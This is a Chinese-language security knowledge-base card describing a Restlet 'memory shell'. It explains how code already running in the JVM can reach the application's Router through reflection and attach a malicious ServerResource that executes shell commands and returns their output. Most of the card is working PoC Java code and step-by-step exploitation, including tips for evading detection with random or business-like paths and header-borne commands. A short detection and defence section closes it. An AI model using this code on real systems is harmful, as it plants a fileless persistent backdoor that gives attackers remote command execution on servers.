---
id: web-java-framework-restlet-router-attach-memshell
title: Restlet 路由内存马：反射 getContext().child→Application.inboundRoot 取 Router 后 attach 恶意 ServerResource
type: scenario
domain: web
path: web/java/framework
technique: restlet-router-attach-memshell
tags:
- java
- restlet
- memshell
- router
- reflection
- webshell
- persistence
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1157
  verified_at: '2026-12-13T13:18:56+08:00'
  notes: 已对照原文通读全文与11张图片核对；getContext().child 与 getCurrent 两条取 Application 路径、反射 inboundRoot 后 router.attach 注册命令 Resource 并回显 whoami 的流程与原文一致；卡片补充了类加载投递前提，边界准确
url: /docs/web/java/framework/web-java-framework-restlet-router-attach-memshell/
draft: false
kb_aliases:
- Restlet 内存马
- Restlet Router attach
- inboundRoot 反射
- getContext getCurrent
- Restlet 动态路由
- Restlet route memshell
---

## 一句话结论

Restlet 应用的路由表由 `Application.inboundRoot`（通常为 `org.restlet.routing.Router`）在内存中维护；在已能执行任意 Java 代码的前提下，从 `ServerResource.getContext()` 得到的 Context 反射 `child`（Application）再反射 `inboundRoot`（Router），调用 `router.attach("/command", 恶意Resource.class)` 即可动态注册一条新路由，该路由的 `represent()` 执行命令并回显，形成无文件、免重启的路由型内存马。

## 原理

- Restlet 的应用入口是 `Application.createInboundRoot()` 返回的 Router，`router.attach("/hello", HelloWorldResource.class)` 会把 `TemplateRoute(pattern, resourceClass)` 加入 Router 的 `routes`（`RouteList`）；请求匹配 pattern 后实例化对应 `ServerResource` 并调用带 `@Get` 的方法。
- 运行中的 Resource 天然带有获取应用上下文的接口：
  - `getContext()`：返回当前 `Context`；其实例（`ChildContext`）的 `child` 字段指向所属 Application；
  - `getCurrent()`：直接返回当前线程绑定的 Application。
- Application 的私有字段 `inboundRoot` 保存 Router。反射读取该字段后，`attach(String, Class)` 是公开 API，可把任意 `ServerResource` 子类注册到新路径；注册即时生效，不需要改配置或写文件。
- 恶意 Resource 在 `represent()` 里读取 `getQueryValue("command")`/`getHeader` 作为命令，`Runtime.getRuntime().exec()` 执行并读 stdout 返回，即得到稳定的命令回显通道。
- 为什么成立：Restlet 把“路由注册”暴露成运行时可变的对象图，而 Java 反射可以穿透私有字段；应用内部代码（由表达式注入/反序列化/文件上传等原语执行）与攻击者代码共享同一 JVM，因此可以直接改路由表。注意本卡聚焦“贴马”步骤：若恶意 Resource 类尚不在 classpath，需要先用既有类加载原语（defineClass/TemplatesImpl 等）把类定义进内存，属于前置投递问题。
- 找不到直接 API 时，可用 java-object-searcher 一类工具从线程 `ThreadLocalMap` 搜到 `Application` 实例，再取 `inboundRoot`（article 的搜索路径：Thread → threadLocals → table → value=Application → inboundRoot=Router）。

## 触发条件

- 目标为运行中的 Restlet 应用（`org.restlet` 包在 classpath，应用入口继承 `Application`）。
- 攻击者已具备执行任意 Java 代码的原语（表达式注入、反序列化、脚本引擎等），且该代码运行在应用 JVM 内。
- `getContext()`/`getCurrent()` 可用，或能从对象图搜到 Application；无 SecurityManager 阻止反射 `setAccessible`。
- 恶意 `ServerResource` 子类可被定义/加载（应用自身类、或通过 defineClass 注入的字节码）。

## 利用步骤

1. 确认 Restlet：响应头/异常页/依赖中可见 `org.restlet`，路由行为符合 Router/ServerResource。
2. 在可执行代码中获取 Application：
   - `Context ctx = getContext(); Object app = getFieldValue(ctx, "child");`
   - 或 `Application app = getCurrent();`
   - 或 java-object-searcher 从线程 ThreadLocal 搜 Application。
3. 反射取 `Router router = (Router) getFieldValue(app, "inboundRoot");`。
4. 注册恶意资源：`router.attach("/command", CommandResource.class);`（CommandResource 为执行命令并回显的 ServerResource；若类不在 classpath，先 defineClass 注入）。
5. 访问 `GET /command?command=whoami` 验证回显；命令按 OS 包装（`cmd /c` 或 `/bin/sh -c`）。
6. 按需注册多个路径或带随机前缀的路径降低被发现概率；完成后可 `router.detach(route)` 清理。

## PoC

```java
public static class AddRouterMemshellResource extends ServerResource {
    @Get
    public String represent() throws ResourceException {
        Context context = getContext();
        Object app = getFieldValue(context, "child");          // ChildContext.child = Application
        // 或：Application app = getCurrent();
        Router router = (Router) getFieldValue(app, "inboundRoot");
        router.attach("/command", CommandResource.class);      // 动态注册
        return "router memshell added successfully!";
    }
}
public static class CommandResource extends ServerResource {
    @Get
    public String represent() throws ResourceException {
        String command = getQueryValue("command");
        if (command == null || command.isEmpty()) {
            setStatus(Status.CLIENT_ERROR_BAD_REQUEST);
            return "No command provided!";
        }
        String os = System.getProperty("os.name").toLowerCase();
        String finalCommand = os.contains("win") ? "cmd /c " + command : "/bin/sh -c " + command;
        StringBuilder output = new StringBuilder();
        try {
            Process process = Runtime.getRuntime().exec(finalCommand);
            BufferedReader reader = new BufferedReader(new InputStreamReader(process.getInputStream()));
            String line;
            while ((line = reader.readLine()) != null) output.append(line).append("\n");
            process.waitFor();
        } catch (Exception e) {
            return "Error executing command: " + e.getMessage();
        }
        return output.toString();
    }
}
public static Object getFieldValue(Object obj, String fieldName) {
    Class<?> clazz = obj.getClass();
    while (clazz != null) {
        try {
            Field field = clazz.getDeclaredField(fieldName);
            field.setAccessible(true);
            return field.get(obj);
        } catch (NoSuchFieldException e) {
            clazz = clazz.getSuperclass();
        } catch (IllegalAccessException e) {
            return null;
        }
    }
    return null;
}
```

## 变体与关联

- 变体：用 `getCurrent()` 直接取 Application，少一次 `child` 反射；或从 Thread/ThreadLocal 对象图搜索 Application（无 API 场景）。
- 变体：为躲避基于固定路径的检测，attach 随机路径/与业务相近的路径，或把命令参数放到 Header。
- 关联：[[web-java-framework-restlet-route-setnext-filter-memshell]]（不止新增路由，而是替换已有路由的 Filter 处理链）；[[web-java-framework-blade-route-memshell]]（Blade 的 RouteMatcher 动态注册，思路同构）；[[web-java-framework-spring-mvc-dynamic-controller-memshell]]（Spring MVC 动态控制器）。
- 边界：恶意 Resource 类必须可加载；Restlet 版本/自定义 Router 子类可能改变 inboundRoot 结构；SecurityManager/反射过滤会阻断；应用重启后路由表丢失（无持久化）。

## 检测与防御

- 检测：运行期 Router.routes 出现新增的、指向非常规 Resource 类的 TemplateRoute；访问不存在于部署配置的路径却返回正常页面/命令输出；堆 dump 中 `inboundRoot→routes` 出现异常类名；`getContext().child`/`inboundRoot` 字段被反射访问的迹象（JFR/字节码监控）。
- 防御：对表达式/反序列化等入口做严格修复，杜绝任意代码执行这一前提；升级 Restlet 并限制反射（SecurityManager 已弃用，优先进程隔离）；对路由表做运行期基线校验；Resource 类只允许来自受信 classloader。
- 加固：把命令执行/动态类定义纳入 RASP 监控；定期对比 Router 路由与部署清单；最小权限运行。
